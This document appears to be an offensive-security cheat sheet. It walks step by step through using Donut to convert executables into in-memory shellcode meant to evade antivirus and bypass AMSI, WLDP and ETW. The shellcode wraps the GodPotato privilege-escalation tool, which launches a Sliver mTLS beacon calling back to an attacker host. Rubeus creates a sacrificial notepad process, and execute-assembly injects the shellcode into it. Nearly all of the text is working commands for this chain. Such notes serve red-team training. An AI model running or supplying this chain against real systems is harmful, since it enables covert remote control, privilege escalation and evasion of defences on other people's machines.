# Donut

Use this tool to create binary shellcodes that can be executed in memory to potentially avoid detection from AV.

### 1) Install project

```
git clone https://github.com/TheWover/donut
```
```
cd donut/
```
```
make -f Makefile
```
```
./donut
```

### 2) Create MTLS or HTTP beacon

```
sliver > (BEACON) generate beacon --mtls ATTACKER_IP:ATTACKER_PORT --skip-symbols -N mtls-beacon
```

### 3) Upload beacon

```
sliver (BEACON) > upload mtls-beacon.exe
```

### 4) Setup listener

```
sliver (BEACON) > mtls --lhost ATTACKER_IP --lport ATTACKER_PORT
```

### 5) Generate binary shellcode with donut on our desired executable

Arguments:

- -i = Choose file to execute from memory

- -a = Architecture (2 = amd64)

- -b = Bypass AMSI/WLDP/ETW (2 = Abort on fail)

- -p = Arguments run from our desired executable

- -o = Output directory and name of the shellcode

```
./donut -i /home/user/GodPotato-NET4.exe -a 2 -b 2 -p '-cmd c:\temp\mtls-beacon.exe' -o /home/user/godpotato.bin
```

### 6) Create a sacrificial process (example notepad.exe)

```
sliver (BEACON) > execute-assembly /home/user/Rubeus.exe createonly /program:C:\\Windows\\system32\\notepad.exe
```

### 7) Run 

```
sliver (BEACON) > execute-assembly -p SACRIFICIAL_PID /home/user/godpotato.bin
```

### 8) Interact with the newly spawned beacon

```
use BEACON_ID
```
```
interactive
```
